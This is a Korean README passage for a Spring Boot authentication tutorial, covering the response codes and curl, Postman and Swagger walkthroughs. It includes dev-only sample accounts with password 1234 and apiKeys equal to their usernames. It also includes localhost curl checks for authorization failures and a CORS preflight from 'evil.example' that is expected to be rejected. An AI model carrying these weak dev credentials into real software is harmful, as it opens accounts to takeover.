  073 부터 같은 인증을 [`CustomAuthenticationFilter`](src/main/java/com/back/global/security/CustomAuthenticationFilter.java) 가 컨트롤러 **전에** 먼저 했고(중복), **085 부터는 필터 한 곳**뿐이다. `Rq` 는 결과를 꺼내 주기만 한다 (091 부터는 `SecurityContextHolder` 에서 꺼냄 — `@RequestScope` 도 없음)
- **인가 코드의 위치**: 021~029 는 컨트롤러(4곳), 030 부터 글·댓글은 엔티티 [`Post`](src/main/java/com/back/domain/post/post/entity/Post.java)·[`PostComment`](src/main/java/com/back/domain/post/postComment/entity/PostComment.java) 의 `checkActorCanModify/Delete`.
  "관리자인가?"(066~ 컨트롤러 `isAdmin()`)는 **081 부터 `SecurityConfig` 의 `hasRole("ADMIN")`**, "로그인했나?" 는 **084 부터 `/api/*/**` authenticated** — URL 단위 인가는 시큐리티, 작성자 확인은 엔티티 (117강)

### 응답 양식: RsData 와 resultCode

모든 응답은 `{ resultCode, msg, data }` 모양입니다. resultCode 는 `"<HTTP 상태코드>-<세부번호>"` 규칙을 따릅니다.

```java
// src/main/java/com/back/global/rsData/RsData.java
public record RsData<T>(
        String resultCode,
        @JsonIgnore int statusCode, // 서버 내부용. JSON 에는 resultCode 로 이미 드러나므로 숨긴다.
        String msg,
        T data
) {
    // data 가 없는 응답(오류 등)용
    public RsData(String resultCode, String msg) {
        this(resultCode, msg, null);
    }

    // "201-1" → "201" → statusCode 201. resultCode 하나만 정하면 HTTP 상태코드까지 결정된다.
    public RsData(String resultCode, String msg, T data) {
        this(resultCode, Integer.parseInt(resultCode.split("-", 2)[0]), msg, data);
    }
}
```

```java
// src/main/java/com/back/global/aspect/ResponseAspect.java (핵심만)
@Around("execution(public com.back.global.rsData.RsData *(..)) && ...컨트롤러 + 매핑 애너테이션...")
public Object handleResponse(ProceedingJoinPoint joinPoint) throws Throwable {
    Object proceed = joinPoint.proceed();       // 컨트롤러 실행. 예외가 나면 여기서 바로 빠져나간다.

    RsData<?> rsData = (RsData<?>) proceed;
    response.setStatus(rsData.statusCode());    // "201-1" → HTTP 201

    return proceed;
}
```

| resultCode | HTTP | 의미 |
|---|---|---|
| `200-1` | 200 | 로그인 성공 (data 에 apiKey·accessToken + `Set-Cookie` 2개) / 로그아웃 / 내 정보 / 수정·삭제 성공 |
| `201-1` | 201 | 글·댓글 작성 / 회원가입 성공 |
| `400-1` | 400 | 요청 형식/검증 오류 (body, 파라미터, 필수 헤더 누락) |
| `401-1` | 401 | 인증 실패 — apiKey 없음 "로그인 후 이용해주세요." (accessToken 만 있어도, `Rq`) / 존재하지 않는 아이디 (로그인) |
| `401-2` | 401 | 인증 실패 — `Bearer ` 형식 아님 (`Rq`) / 비밀번호 불일치 (로그인) |
| `401-3` | 401 | 인증 실패 — accessToken 이 없거나 무효이고, apiKey 도 유효하지 않음 (`Rq`) |
| `403-1` | 403 | 인가 실패 — 글/댓글 **수정** 권한 없음 "{id}번 글 수정 권한이 없습니다." |
| `403-2` | 403 | 인가 실패 — 글/댓글 **삭제** 권한 없음 (030 부터, 그 전에는 삭제도 403-1) |
| `404-1` | 404 | 데이터 없음 (없는 글 번호 등) |
| `409-1` | 409 | 회원가입 — 이미 존재하는 아이디 |

> 같은 `401-1` 이라도 로그인 API 와 `Rq` 에서 뜻이 다릅니다. 숫자 뒷자리는 **API 안에서의 구분**이고, 구체적인 이유는 `msg` 로 확인합니다.

---

## 직접 실행해 보기

### 1. 실행

```bash
./gradlew bootRun    # dev 프로필, 포트 8080
```

- Swagger UI: http://localhost:8080/swagger-ui/index.html
- H2 콘솔: http://localhost:8080/h2-console

처음 실행할 때 [`BaseInitData`](src/main/java/com/back/global/initData/BaseInitData.java) 가 샘플 회원 5명과 글/댓글을 만듭니다.

| id | username | nickname | password (DB 에는 BCrypt 해시, 069~) | apiKey (dev·test, 041~) |
|---|---|---|---|---|
| 1 | system | 시스템 | 1234 | `system` |
| 2 | admin | 관리자 | 1234 | `admin` |
| 3 | user1 | 유저1 | 1234 | `user1` |
| 4 | user2 | 유저2 | 1234 | `user2` |
| 5 | user3 | 유저3 | 1234 | `user3` |

> 샘플 회원은 로그인하지 않아도 `Authorization: Bearer user1` 로 바로 요청할 수 있습니다(041). 운영(prod) 프로필에서는 UUID 그대로입니다(042).
> **V3 이하에서 만든 `db_dev.mv.db` 가 있으면** 회원이 이미 있어 샘플 데이터 생성을 건너뛰므로 apiKey 가 UUID 로 남습니다. 파일을 지우고 다시 실행하세요.
> **V4 이하에서 만든 `db_dev.mv.db` 가 있으면** 비밀번호가 평문 `1234` 로 남아 있어 **로그인이 401-1** 입니다(069 부터 BCrypt 로 비교). 역시 파일을 지우고 다시 실행하세요.
> 관리자 API(`/api/v1/adm/**`, 063~)는 `admin`·`system` 만 쓸 수 있습니다 → `Authorization: Bearer admin`.

### 2. 회원가입 · 로그인으로 apiKey 받기 (Swagger UI)

**회원가입** `POST /api/v1/members` → Try it out → `{ "username": "...", "password": "1234", "nickname": "..." }`

![Swagger UI: 회원가입 201](docs/images/swagger-join-201.png)

같은 username 으로 한 번 더 Execute 하면 409:

![Swagger UI: 회원가입 409 중복](docs/images/swagger-join-409.png)

**로그인** `POST /api/v1/members/login` → `{ "username": "user1", "password": "1234" }` → 응답의 `data.apiKey` 가 신분증입니다.

![Swagger UI: 로그인 200, data.apiKey](docs/images/swagger-login-200.png)

Swagger UI 에서 인증하는 방법은 두 가지입니다.

- **쿠키** (037, 51강~): Swagger UI 에서 로그인하면 브라우저가 HttpOnly 쿠키(apiKey, 052 부터 accessToken 도)를 저장하고 이후 요청에 자동으로 실어 보냅니다.
  아래 화면의 curl 에 Authorization 헤더가 없는데도 200 입니다. `DELETE /logout` 을 실행하면 쿠키가 지워집니다(043).

![Swagger UI: 로그인 후 내 정보 — Authorization 헤더 없이 쿠키로 200-1](docs/images/swagger-me-cookie.png)

- **Authorize 버튼** (044, 57강~): 오른쪽 위 **Authorize** → Value 에 `user1`(샘플 회원 apiKey) 또는 `{apiKey} {accessToken}` → 이후 요청에 `Authorization: Bearer <값>` 이 붙습니다. `Bearer ` 는 Swagger UI 가 붙이므로 쓰지 않습니다.

![Swagger UI Authorize 대화상자: bearerAuth (http, Bearer)](docs/images/swagger-authorize.png)

### 3. Postman 으로 글·댓글 요청

저장소에 컬렉션이 들어 있습니다: [`postman/auth.postman_collection.json`](postman/auth.postman_collection.json)

1. Postman → **Import** → 위 파일
2. `회원/로그인` **Send** → Post-response 스크립트가 응답의 apiKey 를 콜렉션 변수 `apiKey` 에 저장 (22강)
3. `글/작성` **Send** → 요청의 Authorization 탭은 **Inherit auth from parent**.
   **콜렉션**의 Authorization 탭에 `Bearer Token` · `{{apiKey}}` 가 한 번만 설정되어 있어 (26강)
   `Authorization: Bearer <apiKey>` 헤더가 자동으로 붙습니다 → `201`, `authorName: "유저1"`
4. `글/수정 - 남의 글 (403)`, `댓글/삭제 - 남의 댓글 (403)` 등으로 인가 실패를 확인 (27~30강, 삭제는 403-2)
5. `회원/내 정보` (40강), `회원/내 정보 - 쿠키로 인증 (51강)` — 후자는 헤더 없이 Postman 쿠키 저장소의 `apiKey` 쿠키로 인증
6. `회원/내 정보 - accessToken 우선 (75강)` — `Bearer wrong-api-key {{accessToken}}`: apiKey 가 틀려도 로그인 때 저장한 accessToken 으로 200 (053)
7. `회원/내 정보 - 무효 accessToken → 재발급 (88강)` — `Bearer {{apiKey}} wrong-access-token`: 200 + 응답 헤더 `Authorization` 에 새 토큰.
   콜렉션 Post-response 스크립트가 그 값으로 `accessToken` 변수를 갱신하고, 다음 요청 `재발급 받은 토큰으로` 가 그 토큰으로 200 (061~062)
8. `관리자/회원 다건 (93강)` 등 — `Bearer admin` 이면 200, `회원 다건 - 일반 회원` 은 `Bearer user1` 이라 403-1 (063~067).
   081 부터 이 403-1 은 컨트롤러가 아니라 **시큐리티**(`hasRole("ADMIN")` → `AccessDeniedHandler`)가 컨트롤러 앞에서 냅니다
9. `로그아웃/로그아웃` (55강) — 쿠키 2개 삭제 + 콜렉션 변수 `apiKey`·`accessToken` 비우기. 그래서 콜렉션 **맨 끝**에 있습니다 (043)
10. 로그인 body 를 `user2` 로 바꿔 다시 로그인 → 이후 요청은 모두 `유저2` 의 신분으로

> Postman 도 브라우저처럼 **쿠키 저장소**가 있어, 로그인 후에는 모든 요청에 `apiKey` 쿠키가 동행합니다(50강).
> 그래서 "인증 없음 (401-1)" 을 확인하는 요청은 Pre-request 스크립트에서 쿠키를 지우고 보냅니다. ([037](#037--인증-시-헤더가-없으면-apikey-쿠키-사용))

| 수준 | Authorization 설정 |
|---|---|
| 콜렉션 | Bearer Token `{{apiKey}}` |
| `회원` 폴더 | No Auth (가입·로그인은 apiKey 가 없을 때 하는 요청) |
| `관리자` 폴더 | No Auth — 요청마다 `Bearer admin` 또는 `Bearer user1` (샘플 apiKey) |
| `로그아웃` 폴더 | No Auth |
| 그 밖의 요청 | Inherit (예외: `작성 - 없는 apiKey`·`내 정보`·`accessToken 우선`·`재발급` 요청들은 요청 수준에서 덮어쓰기, `Bearer 아님`·`쿼리스트링` 은 No Auth) |

**Postman CLI 로 컬렉션 전체 실행** (`./gradlew bootRun` 상태에서, 몇 번을 실행해도 같은 결과)

```bash
postman collection run postman/auth.postman_collection.json
```

![Postman CLI (V6): 비로그인 401-1·관리자 403-1 은 시큐리티가 응답, 모양은 그대로라 requests 28 · assertions 34 · failed 0](docs/images/postman-cli-v6.png)

<details><summary>V5 시점 캡처 (074)</summary>

![Postman CLI V5: 회원 폴더(재발급 2개 포함) + 관리자 폴더(200, 403-1) + 로그아웃 폴더](docs/images/postman-cli-v5.png)

</details>

### 4. curl 로 확인

```bash
# 1) 샘플 회원은 로그인 없이 (dev·test, 041)
curl -s localhost:8080/api/v1/members/me -H "Authorization: Bearer user1"

# 2) 로그인 → apiKey·accessToken 을 변수에, Set-Cookie 2개를 jar.txt 에 (jq 가 없으면 응답에서 복사)
R=$(curl -s -c jar.txt -X POST localhost:8080/api/v1/members/login \
  -H 'Content-Type: application/json' -d '{"username":"user2","password":"1234"}')
K=$(echo $R | jq -r .data.apiKey); T=$(echo $R | jq -r .data.accessToken)

# 3) 앱 방식: Bearer {apiKey} {accessToken} / 웹 방식: 쿠키 2개(-b jar.txt) — 결과는 같다
curl -s localhost:8080/api/v1/members/me -H "Authorization: Bearer $K $T"
curl -s localhost:8080/api/v1/members/me -b jar.txt

# 4) accessToken 우선(apiKey 가 틀려도 200) (053) / 토큰만 보내도 200 — 085 부터 (053~084 에는 "apiKey 필수" 로 401-1)
curl -s localhost:8080/api/v1/members/me -H "Authorization: Bearer wrong-api-key $T"
curl -s localhost:8080/api/v1/members/me -b "accessToken=$T"

# 5) 로그아웃 → 쿠키 2개 삭제 → 401-1 (043, 052). 084 부터는 시큐리티가 컨트롤러 앞에서 401-1
curl -s -b jar.txt -c jar.txt -X DELETE localhost:8080/api/v1/members/logout
curl -s localhost:8080/api/v1/members/me -b jar.txt

# 6) 인증 실패 401-2 (Bearer 아님) / 401-3 (없는 키) — 073 부터 필터가 컨트롤러 전에 응답 (092 부터 "data": null 포함)
#    인가 실패 403-1 / 403-2 (3번 글의 작성자는 user2 → user1 로)
curl -s localhost:8080/api/v1/members/me -H "Authorization: user1"
curl -s localhost:8080/api/v1/members/me -b 'apiKey=wrong-api-key'
curl -s -X PUT localhost:8080/api/v1/posts/3 -H "Authorization: Bearer user1" \
  -H 'Content-Type: application/json' -d '{"title":"hacked","content":"hacked"}'
curl -s -X DELETE localhost:8080/api/v1/posts/3 -H "Authorization: Bearer user1"

# 7) 무효 accessToken + 유효 apiKey → 200 + 새 토큰 (응답 헤더 Authorization, Set-Cookie accessToken) (061)
curl -s -D - -o /dev/null localhost:8080/api/v1/members/me -H "Authorization: Bearer user1 wrong-access-token" | grep -i -E '^(authorization|set-cookie)'

# 8) 관리자 API: admin 200 / user1 403-1 (063~067, 081 부터 시큐리티가 응답)
curl -s localhost:8080/api/v1/adm/posts/count -H "Authorization: Bearer admin"
curl -s localhost:8080/api/v1/adm/members -H "Authorization: Bearer user1"

# 9) 비로그인 글 작성 → 시큐리티가 401-1 (084, 컨트롤러는 실행되지 않음)
curl -s -X POST localhost:8080/api/v1/posts -H 'Content-Type: application/json' -d '{"title":"t","content":"c"}'

# 10) 쿠키 속성 (101): Domain=localhost 라 127.0.0.1 로 접속하면 쿠키가 안 붙는다. Secure 지만 localhost 는 http 도 예외로 보낸다
curl -s -D - -o /dev/null -X POST localhost:8080/api/v1/members/login \
  -H 'Content-Type: application/json' -d '{"username":"user2","password":"1234"}' | grep -i set-cookie

# 11) 시큐리티 기본 로그아웃은 꺼짐 → 404 (098) / CORS preflight: 허용 오리진 200, 그 외 403 "Invalid CORS request" (102)
curl -s -o /dev/null -w '%{http_code}\n' localhost:8080/logout
curl -s -o /dev/null -D - -X OPTIONS localhost:8080/api/v1/posts \
  -H 'Origin: http://localhost:3000' -H 'Access-Control-Request-Method: POST' | grep -i -E '^(HTTP|access-control)'
curl -s -X OPTIONS localhost:8080/api/v1/posts -H 'Origin: https://evil.example' -H 'Access-Control-Request-Method: POST'
```

![curl V7 (8081 에서 실행): 쿠키 속성, 필터·시큐리티 오류 JSON 의 data: null, /logout 404, CORS preflight 200 / 403](docs/images/curl-v7.png)

<details><summary>V6 시점 캡처 (086) — 1)~9) 전체</summary>

![curl V6: Bearer user1, 로그인, 헤더·쿠키 인증, accessToken 우선, 토큰만 200, 로그아웃 후 401-1, 필터 401-2·401-3, 403-1·403-2, 재발급(쿠키 1개), 관리자 API, 비로그인 작성 401-1](docs/images/curl-v6.png)

</details>

<details><summary>V5 시점 캡처 (074)</summary>

![curl V5](docs/images/curl-v5.png)

</details>

<details><summary>V4 시점 캡처 (054)</summary>

![curl V4](docs/images/curl-v4.png)

</details>

| 상황 | HTTP | resultCode | 어디서 걸리나 |
|---|---|---|---|
| 성공 | 201 / 200 | `201-1` / `200-1` | 컨트롤러 반환 → `ResponseAspect` |
| 인증 정보 없이 로그인 필요 API (작성·수정·삭제, 내 정보) | 401 | `401-1` | 시큐리티 인가(`/api/*/**` authenticated) → `AuthenticationEntryPoint` (084~) |
| 허용되지 않은 오리진의 CORS 요청 | 403 | (본문 `Invalid CORS request`) | 시큐리티 `CorsFilter` (102~) — RsData 가 아님 |
| 헤더가 `Bearer ` 아님 (쿠키가 있어도) | 401 | `401-2` | `CustomAuthenticationFilter` 가 직접 응답 (073~) |
| accessToken 없음·무효 + 없는 apiKey | 401 | `401-3` | 〃 |
| 관리자 API 에 관리자가 아닌 회원 | 403 | `403-1` | 시큐리티 인가(`hasRole("ADMIN")`) → `AccessDeniedHandler` (081~) |
| 남의 글·댓글 수정 / 삭제 | 403 | `403-1` / `403-2` | 엔티티 `checkActorCanModify/Delete` → `ServiceException` → `GlobalExceptionHandler` |
| title 누락 | 400 | `400-1` | `@Valid` body → `MethodArgumentNotValidException` |

> 016 시점의 화면(헤더 길이 오류 400-1, 헤더 누락 스프링 기본 오류)은 [016 섹션](#016--authorization-bearer-헤더)에,
> V2 끝(026) 시점의 401 화면은 [026 섹션](#026--인증-로직을-rqgetactor-로-모으기)에, V3 끝(038) 화면은 `docs/images/curl-v3.png` 에 있습니다.

### 5. (참고) H2 콘솔에서 apiKey 직접 보기

로그인 API 가 생기기 전(008 단계)에 쓰던 방법입니다. DB 에 무엇이 저장되는지 보는 용도로 남겨 둡니다.

**① 접속** — JDBC URL `jdbc:h2:./db_dev`, User Name `sa`, Password 비움 → **Connect**

![H2 콘솔 로그인 화면](docs/images/h2-login.png)

**② 조회**

```sql
SELECT ID, USERNAME, NICKNAME, API_KEY FROM MEMBER;
```

![H2 콘솔에서 회원별 apiKey 조회](docs/images/h2-member-apikey.png)

> - dev 프로필은 **파일 DB**(`./db_dev.mv.db`)를 씁니다. 샘플 데이터는 회원이 없을 때만 만들어지므로 재시작해도 apiKey 는 그대로입니다.
> - `db_dev.mv.db` 를 지우고 다시 실행하면 샘플 회원이 새로 만들어집니다. 041 부터 샘플 회원의 `API_KEY` 는 username 과 같고, 가입 API 로 만든 회원만 UUID 입니다. (스크린샷은 V1 시점의 UUID)
> - 프로젝트를 여러 위치(IDE, 다른 폴더)에서 실행하면 `./db_dev` 도 위치마다 따로 생깁니다. 키가 안 맞으면 실행 위치를 확인하세요.

---

## 단계별 태그로 이동하기

모든 커밋에 같은 번호의 태그(`001`, `002`, ...)가 붙어 있습니다.

```bash
git tag                      # 단계 목록
git checkout 004             # 4번째 단계 시점의 코드로 이동 (detached HEAD)
git diff 003 004             # 한 단계에서 무엇이 바뀌었는지
git checkout main            # 최신으로 복귀
```

GitHub 에서는 `https://github.com/zoek1211/auth/tree/<태그>` 로 해당 시점 코드를,
`https://github.com/zoek1211/auth/compare/<이전태그>...<태그>` 로 변경분을 볼 수 있습니다.

실행/테스트:

```bash
./gradlew test       # 전체 테스트
./gradlew bootRun    # dev 프로필로 실행 → http://localhost:8080/swagger-ui/index.html
```

> 이전 단계를 실행해 볼 때는 `db_dev.mv.db` 를 지우고 실행하세요. 단계마다 테이블 구조(apiKey 컬럼, unique 등)가 달라서 기존 파일 DB 와 충돌할 수 있습니다.

## 단계 요약표

> 태그를 누르면 이 README 의 해당 단계 설명으로, **코드**를 누르면 GitHub 에서 그 태그 시점의 코드로 갑니다. (스펙·계획만 바꾼 docs 커밋은 태그가 스펙 문서로 연결됩니다)

| 태그 | 내용 | 강의 | 강사 태그 | 이슈 |
|---|---|---|---|---|
| [`001`](#001--스펙과-구현-계획) · [코드](https://github.com/zoek1211/auth/tree/001) | 스펙과 구현 계획 문서 | - | - | - |
| [`002`](#002--068-기반-코드-가져오기) · [코드](https://github.com/zoek1211/auth/tree/002) | 068 기반 코드 가져오기 (Spring Boot 4.2.0 유지) | 1~2강 | [`002`](https://github.com/jhs512/p-14181-2/tree/002) | [#1](https://github.com/zoek1211/auth/issues/1) |
| [`003`](#003--member-엔티티와-샘플-회원) · [코드](https://github.com/zoek1211/auth/tree/003) | Member 엔티티 + 샘플 회원 5명 | 4강 | [`004`](https://github.com/jhs512/p-14181-2/tree/004) | [#2](https://github.com/zoek1211/auth/issues/2) |
| [`004`](#004--글댓글-작성자와-dto) · [코드](https://github.com/zoek1211/auth/tree/004) | 글·댓글 작성자 연관관계 + DTO(authorId/authorName/postId) | 5~8강 | [`005`](https://github.com/jhs512/p-14181-2/tree/005), [`006`](https://github.com/jhs512/p-14181-2/tree/006), [`006-2`](https://github.com/jhs512/p-14181-2/tree/006-2), [`007`](https://github.com/jhs512/p-14181-2/tree/007) | [#3](https://github.com/zoek1211/auth/issues/3) |
| [`005`](#005--username-으로-요청자-식별) · [코드](https://github.com/zoek1211/auth/tree/005) | 글 작성 시 username 파라미터로 작성자 식별 | 9강 | [`009`](https://github.com/jhs512/p-14181-2/tree/009), [`009-2`](https://github.com/jhs512/p-14181-2/tree/009-2) | [#4](https://github.com/zoek1211/auth/issues/4) |
| [`006`](#006--password-로-사칭-방지) · [코드](https://github.com/zoek1211/auth/tree/006) | password 검증으로 사칭 방지 | 10강 | [`010`](https://github.com/jhs512/p-14181-2/tree/010) | [#5](https://github.com/zoek1211/auth/issues/5) |
| [`007`](#007--serviceexception-으로-오류-응답-통일) · [코드](https://github.com/zoek1211/auth/tree/007) | ServiceException 으로 인증 실패 응답 통일 (401) | 11~12강 | [`011`](https://github.com/jhs512/p-14181-2/tree/011), [`011-2`](https://github.com/jhs512/p-14181-2/tree/011-2), [`011-3`](https://github.com/jhs512/p-14181-2/tree/011-3) | [#6](https://github.com/zoek1211/auth/issues/6) |
| [`008`](#008--apikey-인증) · [코드](https://github.com/zoek1211/auth/tree/008) | apiKey 인증으로 전환 | 14~15강 (13·16·17강) | [`014`](https://github.com/jhs512/p-14181-2/tree/014), [`015`](https://github.com/jhs512/p-14181-2/tree/015) | [#7](https://github.com/zoek1211/auth/issues/7) |
| [`009`](#009--정리-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/009) | 정리: 강의 코드와 다른 점, 계획 체크 | - | - | - |
| [`010`](#목차) · [코드](https://github.com/zoek1211/auth/tree/010) | README 코드 설명 · 스니펫 · 스크린샷 | - | - | - |
| [`011`](SPEC-V2.md) · [코드](https://github.com/zoek1211/auth/tree/011) | 작업지침(CLAUDE.md), V2 스펙(18~24강), 구현 계획 | - | - | - |
| [`012`](#012--회원가입-api) · [코드](https://github.com/zoek1211/auth/tree/012) | 회원가입 API + MemberDto | 18강 | [`018`](https://github.com/jhs512/p-14181-2/tree/018), [`018-2`](https://github.com/jhs512/p-14181-2/tree/018-2) | [#8](https://github.com/zoek1211/auth/issues/8) |
| [`013`](#013--중복-체크를-서비스로-리팩토링) · [코드](https://github.com/zoek1211/auth/tree/013) | username 중복 체크를 서비스로 이동 (리팩토링) | 19강 | [`019`](https://github.com/jhs512/p-14181-2/tree/019) | [#9](https://github.com/zoek1211/auth/issues/9) |
| [`014`](#014--로그인-api--apikey-발급) · [코드](https://github.com/zoek1211/auth/tree/014) | 로그인 API, 성공 시 apiKey 반환 | 20강 | [`020`](https://github.com/jhs512/p-14181-2/tree/020), [`020-2`](https://github.com/jhs512/p-14181-2/tree/020-2) | [#10](https://github.com/zoek1211/auth/issues/10) |
| [`015`](#015--postman-콜렉션-변수-apikey-자동-갱신) · [코드](https://github.com/zoek1211/auth/tree/015) | Postman 컬렉션: 콜렉션 변수 apiKey, 로그인 시 자동 갱신 | 21~22강 | - | [#11](https://github.com/zoek1211/auth/issues/11) |
| [`016`](#016--authorization-bearer-헤더) · [코드](https://github.com/zoek1211/auth/tree/016) | apiKey 를 Authorization: Bearer 헤더로 + Postman Bearer Token | 23~24강 | [`023`](https://github.com/jhs512/p-14181-2/tree/023) | [#12](https://github.com/zoek1211/auth/issues/12) |
| [`017`](#017--정리-v2-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/017) | 정리: V2 강의 코드와 다른 점, 계획 체크, README 개요 · 스크린샷 | - | - | - |
| [`018`](SPEC-V2.md) · [코드](https://github.com/zoek1211/auth/tree/018) | V2 확장: 25~34강(Part B) 스펙·계획 | - | - | - |
| [`019`](#019--헤더-누락도-rsdata-로-missingrequestheaderexception) · [코드](https://github.com/zoek1211/auth/tree/019) | 헤더 누락(MissingRequestHeaderException) → RsData 400-1 | 25강 | [`025`](https://github.com/jhs512/p-14181-2/tree/025) | [#13](https://github.com/zoek1211/auth/issues/13) |
| [`020`](#020--postman-인증정보-상속-콜렉션--폴더--요청) · [코드](https://github.com/zoek1211/auth/tree/020) | Postman: 콜렉션 수준 Bearer, 폴더·요청은 상속 | 26강 | - | [#14](https://github.com/zoek1211/auth/issues/14) |
| [`021`](#021--글-수정-인증--인가작성자-본인만) · [코드](https://github.com/zoek1211/auth/tree/021) | 글 수정: 인증 + 인가(작성자 본인만, 403-1) | 27강 | [`027`](https://github.com/jhs512/p-14181-2/tree/027) | [#15](https://github.com/zoek1211/auth/issues/15) |
| [`022`](#022--글-삭제-인증--인가) · [코드](https://github.com/zoek1211/auth/tree/022) | 글 삭제: 인증 + 인가(403-1) | 28강 | [`028`](https://github.com/jhs512/p-14181-2/tree/028) | [#16](https://github.com/zoek1211/auth/issues/16) |
| [`023`](#023--댓글-작성-작성자--요청자) · [코드](https://github.com/zoek1211/auth/tree/023) | 댓글 작성: 인증, 작성자 = 요청자 (user1 고정 제거) | 29강 | [`029`](https://github.com/jhs512/p-14181-2/tree/029) | [#17](https://github.com/zoek1211/auth/issues/17) |
| [`024`](#024--댓글-수정삭제-인증--인가) · [코드](https://github.com/zoek1211/auth/tree/024) | 댓글 수정·삭제: 인증 + 인가(댓글 작성자 본인만, 403-1) | 30강 | [`030`](https://github.com/jhs512/p-14181-2/tree/030) | [#18](https://github.com/zoek1211/auth/issues/18) |
| [`025`](#025--rq-requestscope-빈과-프록시) · [코드](https://github.com/zoek1211/auth/tree/025) | Rq @RequestScope 빈 + 프록시 동작 테스트(RqTest) | 31~32강 | [`031`](https://github.com/jhs512/p-14181-2/tree/031), [`032`](https://github.com/jhs512/p-14181-2/tree/032) | [#19](https://github.com/zoek1211/auth/issues/19) |
| [`026`](#026--인증-로직을-rqgetactor-로-모으기) · [코드](https://github.com/zoek1211/auth/tree/026) | 인증 로직을 Rq.getActor() 로 모으기 (401-1/2/3) | 33~34강 | [`033`](https://github.com/jhs512/p-14181-2/tree/033) | [#20](https://github.com/zoek1211/auth/issues/20) |
| [`027`](#027--정리-v2-part-b-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/027) | 정리: V2 Part B 강의 코드와 다른 점, 계획 체크, README 개요·흐름도·Q&A | - | - | - |
| [`028`](SPEC-V3.md) · [코드](https://github.com/zoek1211/auth/tree/028) | V3 스펙·계획 (35~52강) | - | - | - |
| [`029`](#029--rq-를-싱글톤으로-requestscope-제거) · [코드](https://github.com/zoek1211/auth/tree/029) | Rq 에서 @RequestScope 제거 (싱글톤), RqTest 새 계약 | 34~35강 | [`035`](https://github.com/jhs512/p-14181-2/tree/035) | [#21](https://github.com/zoek1211/auth/issues/21) |
| [`030`](#030--권한-체크를-엔티티로-삭제는-403-2) · [코드](https://github.com/zoek1211/auth/tree/030) | 권한 체크를 엔티티 메서드로, 삭제는 403-2 | 36강 | [`036`](https://github.com/jhs512/p-14181-2/tree/036) | [#22](https://github.com/zoek1211/auth/issues/22) |
| [`031`](#031--401-1-로그인-후-이용해주세요) · [코드](https://github.com/zoek1211/auth/tree/031) | 인증 정보 없음 → 401-1 "로그인 후 이용해주세요." | 37강 | [`037`](https://github.com/jhs512/p-14181-2/tree/037) | [#23](https://github.com/zoek1211/auth/issues/23) |
| [`032`](#032--글-권한-메시지에-글-번호--글-인증인가-테스트-보강) · [코드](https://github.com/zoek1211/auth/tree/032) | 글 403 메시지에 글 번호, 글 인증·인가 테스트 보강 | 38강 | [`038`](https://github.com/jhs512/p-14181-2/tree/038), [`038-2`](https://github.com/jhs512/p-14181-2/tree/038-2), [`038-3`](https://github.com/jhs512/p-14181-2/tree/038-3) | [#24](https://github.com/zoek1211/auth/issues/24) |
| [`033`](#033--댓글-권한-메시지에-댓글-번호--댓글-인증인가-테스트-보강) · [코드](https://github.com/zoek1211/auth/tree/033) | 댓글 403 메시지에 댓글 번호, 댓글 인증·인가 테스트 보강 | 39강 | [`038-2`](https://github.com/jhs512/p-14181-2/tree/038-2), [`039`](https://github.com/jhs512/p-14181-2/tree/039), [`039-2`](https://github.com/jhs512/p-14181-2/tree/039-2) | [#25](https://github.com/zoek1211/auth/issues/25) |
| [`034`](#034--내-정보-api-get-apiv1membersme) · [코드](https://github.com/zoek1211/auth/tree/034) | 내 정보 API GET /api/v1/members/me | 40강 | [`040`](https://github.com/jhs512/p-14181-2/tree/040), [`040-2`](https://github.com/jhs512/p-14181-2/tree/040-2) | [#26](https://github.com/zoek1211/auth/issues/26) |
| [`035`](#035--로그인-성공-시-apikey-쿠키-rqsetcookie) · [코드](https://github.com/zoek1211/auth/tree/035) | 로그인 성공 시 apiKey 쿠키 생성, Rq.setCookie (41~47강 이론은 README) | 41~48강 | [`048`](https://github.com/jhs512/p-14181-2/tree/048), [`048-2`](https://github.com/jhs512/p-14181-2/tree/048-2), [`048-3`](https://github.com/jhs512/p-14181-2/tree/048-3) | [#27](https://github.com/zoek1211/auth/issues/27) |
| [`036`](#036--쿠키에-path-httponly) · [코드](https://github.com/zoek1211/auth/tree/036) | 쿠키 Path=/, HttpOnly (50강: 모든 요청에 쿠키 동행) | 49~50강 | [`049`](https://github.com/jhs512/p-14181-2/tree/049), [`049-2`](https://github.com/jhs512/p-14181-2/tree/049-2) | [#28](https://github.com/zoek1211/auth/issues/28) |
| [`037`](#037--인증-시-헤더가-없으면-apikey-쿠키-사용) · [코드](https://github.com/zoek1211/auth/tree/037) | 인증 시 Authorization 헤더가 없으면 apiKey 쿠키 사용 (헤더 우선) | 51강 | [`051`](https://github.com/jhs512/p-14181-2/tree/051), [`051-2`](https://github.com/jhs512/p-14181-2/tree/051-2) | [#29](https://github.com/zoek1211/auth/issues/29) |
| [`038`](#038--getactor-리팩토링-rqgetheader--rqgetcookievalue) · [코드](https://github.com/zoek1211/auth/tree/038) | getActor 리팩토링: Rq.getHeader / getCookieValue (Optional) | 52강 | [`052`](https://github.com/jhs512/p-14181-2/tree/052), [`052-2`](https://github.com/jhs512/p-14181-2/tree/052-2), [`052-3`](https://github.com/jhs512/p-14181-2/tree/052-3) | [#30](https://github.com/zoek1211/auth/issues/30) |
| [`039`](#039--정리-v3-강의-코드와-다른-점) · [코드](https://github.com/zoek1211/auth/tree/039) | 정리: V3 강의 코드와 다른 점, 계획 체크, README 개요·흐름도·실행 방법·Q&A | - | - | - |
| [`040`](SPEC-V4.md) · [코드](https://github.com/zoek1211/auth/tree/040) | V4 스펙·계획 (53~75강) | - | - | - |
| [`041`](#041--샘플-회원-apikey--username) · [코드](https://github.com/zoek1211/auth/tree/041) | 샘플 회원 5명 apiKey = username (`Member.modifyApiKey`) | 53강 | [`053`](https://github.com/jhs512/p-14181-2/tree/053) | [#31](https://github.com/zoek1211/auth/issues/31) |
| [`042`](#042--appconfig-운영-모드가-아닐-때만) · [코드](https://github.com/zoek1211/auth/tree/042) | `AppConfig.isNotProd()` — 운영에서는 샘플 apiKey 변경 안 함 (static 필드 세터 주입) | 54강 | [`054`](https://github.com/jhs512/p-14181-2/tree/054), [`054-2`](https://github.com/jhs512/p-14181-2/tree/054-2) | [#32](https://github.com/zoek1211/auth/issues/32) |
